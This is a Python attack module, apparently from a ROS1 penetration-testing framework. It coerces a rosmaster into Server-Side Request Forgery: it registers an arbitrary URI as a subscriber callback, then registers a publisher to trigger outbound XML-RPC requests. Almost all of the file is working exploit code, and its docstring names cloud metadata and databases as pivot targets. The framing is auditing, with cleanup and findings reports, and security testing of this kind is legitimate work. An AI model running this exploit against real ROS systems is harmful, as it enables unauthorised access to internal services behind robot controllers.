"""
ros1_xml_ssrf: uses the rosmaster as an SSRF pivot through its XML-RPC API.

The rosmaster notifies topic subscribers (the `publisherUpdate` callback)
by calling the **slave API** URI that the subscriber declared when registering —
arbitrary URI controlled by the registrant. By registering an internal URI as
"subscriber", then forcing a publisher update coerces the master to
sending an outbound XML-RPC request to that URI (Server-Side Request Forgery):
pivot to unexposed internal services (cloud metadata, databases, etc.).

The internal response is not visible (it goes from the master to the target), but the primitive
is demonstrated if the master accepts registration of the arbitrary slave API.
"""
from __future__ import annotations


from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    xmlrpc_proxy,
)

CALLER_ID = "/rosario_ssrf"
_PROBE_TOPIC = "/rosario_ssrf_probe"
_PROBE_TYPE = "std_msgs/String"
_DUMMY_PUB_API = "http://127.0.0.1:1/"  # fake slave API for the triggering publisher


class ROS1XmlSsrfModule(AttackModule):
    MODULE_NAME = "ros1_xml_ssrf"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 5
    DESCRIPTION = "Coerces the rosmaster into sending XML-RPC callbacks to an arbitrary URI (SSRF / internal pivot)."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["ssrf_target_url"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        url = params.ssrf_target_url or "http://127.0.0.1:80/"
        master = xmlrpc_proxy(params.master_uri)
        self.log.info(f"Testing SSRF through rosmaster {params.master_uri} → {url}")

        sub_ok = pub_ok = False
        try:
            # 1) Register the target URI as the slave API of a "subscriber".
            code_s, msg_s, _ = master.registerSubscriber(f"{CALLER_ID}_sub", _PROBE_TOPIC, _PROBE_TYPE, url)
            sub_ok = code_s == 1
            self.log.info(f"registerSubscriber(caller_api={url}) → code={code_s} ({msg_s})")
            # 2) Register a publisher → the master sends publisherUpdate to subscribers
            #    (i.e. sends an outbound XML-RPC request to `url`).
            code_p, msg_p, _ = master.registerPublisher(f"{CALLER_ID}_pub", _PROBE_TOPIC, _PROBE_TYPE, _DUMMY_PUB_API)
            pub_ok = code_p == 1
            self.log.info(f"registerPublisher → code={code_p} ({msg_p}); the master should call {url}")
        except Exception as e:
            raise ConnectionError(f"Could not communicate with the rosmaster: {e}")
        finally:
            # Cleanup: undo both registrations (best-effort).
            for fn, args in (
                (lambda: master.unregisterPublisher(f"{CALLER_ID}_pub", _PROBE_TOPIC, _DUMMY_PUB_API), None),
                (lambda: master.unregisterSubscriber(f"{CALLER_ID}_sub", _PROBE_TOPIC, url), None),
            ):
                try:
                    fn()
                except Exception:
                    pass

        if sub_ok and pub_ok:
            finding = Finding(
                title="Rosmaster can be coerced into an SSRF pivot",
                description=(
                    "The rosmaster accepted registration of an arbitrary slave API and sends XML-RPC callbacks "
                    f"(publisherUpdate) to it: {url}. An unauthenticated attacker can use the "
                    "master to reach unexposed internal services (cloud metadata, databases, "
                    "management panels) — Server-Side Request Forgery."
                ),
                evidence=f"registerSubscriber(caller_api={url})=OK · registerPublisher=OK → forced callback",
                severity=Severity.HIGH, confidence="potential",
            )
            severity = Severity.HIGH
            summary = f"Rosmaster sends XML-RPC callbacks to an arbitrary URI ({url}) — SSRF"
        else:
            finding = Finding(
                title="SSRF primitive not confirmed in the rosmaster",
                description=(
                    "The master did not accept registration of the arbitrary slave API; outbound callback "
                    "coercion could not be demonstrated."
                ),
                evidence=f"registerSubscriber_ok={sub_ok} · registerPublisher_ok={pub_ok}",
                severity=Severity.INFO, confidence="potential",
            )
            severity = Severity.INFO
            summary = "SSRF primitive not confirmed"

        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=severity, summary=summary, findings=[finding], success=True,
        )
